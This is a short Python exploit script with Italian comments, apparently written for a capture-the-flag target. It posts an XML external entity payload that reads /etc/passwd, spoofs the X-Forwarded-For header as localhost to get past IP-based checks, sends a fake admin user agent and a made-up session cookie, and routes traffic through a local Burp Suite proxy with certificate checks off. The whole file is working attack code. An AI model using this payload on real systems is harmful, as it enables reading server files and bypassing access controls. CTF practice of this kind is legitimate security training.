import requests

url = "http://target.ctf/process_xml"

# Payload XXE grezzo
raw_xml = r"""<?xml version="1.0" encoding="UTF-8"?>
<!DOCTYPE foo [ <!ENTITY xxe SYSTEM "file:///etc/passwd"> ]>
<data>&xxe;</data>"""

custom_headers = {
    "Content-Type": "application/xml",
    "X-Forwarded-For": "127.0.0.1", # Finge che veniamo da localhost
    "User-Agent": "AdminBrowser/1.0"
}

# Per intercettare la richiesta con Burp Suite e vedere se è perfetta
proxies = {"http": "http://127.0.0.1:8080"}

response = requests.post(
    url, 
    data=raw_xml, 
    headers=custom_headers, 
    proxies=proxies,
    cookies={"session": "token_falso"},
    verify=False # Fondamentale se usi proxy locali HTTPS
)